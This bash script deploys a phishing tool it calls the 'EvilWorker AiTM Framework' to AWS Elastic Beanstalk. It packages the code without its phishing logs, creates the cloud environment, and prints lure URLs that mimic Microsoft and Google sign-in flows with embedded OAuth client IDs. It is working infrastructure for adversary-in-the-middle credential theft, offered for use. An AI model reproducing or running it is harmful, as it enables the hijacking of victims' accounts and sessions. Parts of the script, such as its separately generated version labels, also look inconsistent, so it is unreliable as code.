#!/bin/bash

# AWS EvilWorker Deployment Script
# This script deploys EvilWorker to AWS Elastic Beanstalk

set -e

echo "🚀 Starting AWS EvilWorker Deployment..."

# Configuration
APP_NAME="evilworker-aws"
ENVIRONMENT_NAME="evilworker-prod"
REGION="us-east-1"
NODE_VERSION="22.15.0"

# Check if AWS CLI is configured
if ! aws sts get-caller-identity > /dev/null 2>&1; then
    echo "❌ AWS CLI not configured. Please run 'aws configure' first."
    exit 1
fi

echo "✅ AWS CLI configured"

# Create application directory
cd clean-evilworker

# Create deployment package
echo "📦 Creating deployment package..."
zip -r ../evilworker-aws-deployment.zip . -x "*.git*" "node_modules/*" "phishing_logs/*" "*.log"

cd ..

# Create Elastic Beanstalk application
echo "🏗️ Creating Elastic Beanstalk application..."
aws elasticbeanstalk create-application \
    --application-name $APP_NAME \
    --description "EvilWorker AiTM Framework on AWS" \
    --region $REGION || echo "Application may already exist"

# Create application version
echo "📤 Uploading application version..."
aws elasticbeanstalk create-application-version \
    --application-name $APP_NAME \
    --version-label "v1.0.0-$(date +%s)" \
    --source-bundle S3Bucket="elasticbeanstalk-$REGION-$(aws sts get-caller-identity --query Account --output text)",S3Key="evilworker-deployment.zip" \
    --region $REGION || {
    echo "📤 Uploading to S3 first..."
    aws s3 cp evilworker-aws-deployment.zip s3://elasticbeanstalk-$REGION-$(aws sts get-caller-identity --query Account --output text)/evilworker-deployment.zip
    aws elasticbeanstalk create-application-version \
        --application-name $APP_NAME \
        --version-label "v1.0.0-$(date +%s)" \
        --source-bundle S3Bucket="elasticbeanstalk-$REGION-$(aws sts get-caller-identity --query Account --output text)",S3Key="evilworker-deployment.zip" \
        --region $REGION
}

# Create environment
echo "🌍 Creating Elastic Beanstalk environment..."
aws elasticbeanstalk create-environment \
    --application-name $APP_NAME \
    --environment-name $ENVIRONMENT_NAME \
    --solution-stack-name "Node.js $NODE_VERSION" \
    --version-label "v1.0.0-$(date +%s)" \
    --option-settings \
        Namespace=aws:autoscaling:launchconfiguration,OptionName=InstanceType,Value=t3.micro \
        Namespace=aws:autoscaling:launchconfiguration,OptionName=IamInstanceProfile,Value=aws-elasticbeanstalk-ec2-role \
        Namespace=aws:elasticbeanstalk:environment,OptionName=EnvironmentType,Value=SingleInstance \
        Namespace=aws:elasticbeanstalk:environment,OptionName=ServiceRole,Value=aws-elasticbeanstalk-service-role \
    --region $REGION || echo "Environment may already exist"

echo "⏳ Waiting for environment to be ready..."
aws elasticbeanstalk wait environment-ready \
    --application-name $APP_NAME \
    --environment-names $ENVIRONMENT_NAME \
    --region $REGION

# Get the URL
ENVIRONMENT_URL=$(aws elasticbeanstalk describe-environments \
    --application-name $APP_NAME \
    --environment-names $ENVIRONMENT_NAME \
    --query 'Environments[0].CNAME' \
    --output text \
    --region $REGION)

echo "🎉 Deployment completed!"
echo "🌐 Your EvilWorker is available at: http://$ENVIRONMENT_URL"
echo ""
echo "📋 Usage:"
echo "  Corporate Login: http://$ENVIRONMENT_URL/c"
echo "  Personal Login: http://$ENVIRONMENT_URL/p"
echo "  Google Login: http://$ENVIRONMENT_URL/g"
echo ""
echo "🔗 Full URLs:"
echo "  Corporate: http://$ENVIRONMENT_URL/login?method=signin&mode=secure&client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c&privacy=on&sso_reload=true&redirect_urI=https%3A%2F%2Flogin.microsoftonline.com%2F"
echo "  Personal: http://$ENVIRONMENT_URL/login?method=signin&mode=secure&client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c&privacy=on&sso_reload=true&redirect_urI=https%3A%2F%2Flogin.live.com%2F"
echo "  Google: http://$ENVIRONMENT_URL/login?method=signin&mode=secure&client_id=717762328687-iludtf96g1hinl76e4lc1b9a82g457nn.apps.googleusercontent.com&privacy=on&sso_reload=true&redirect_urI=https%3A%2F%2Faccounts.google.com%2F"

# Clean up
rm -f evilworker-aws-deployment.zip

echo "✅ Deployment script completed!"
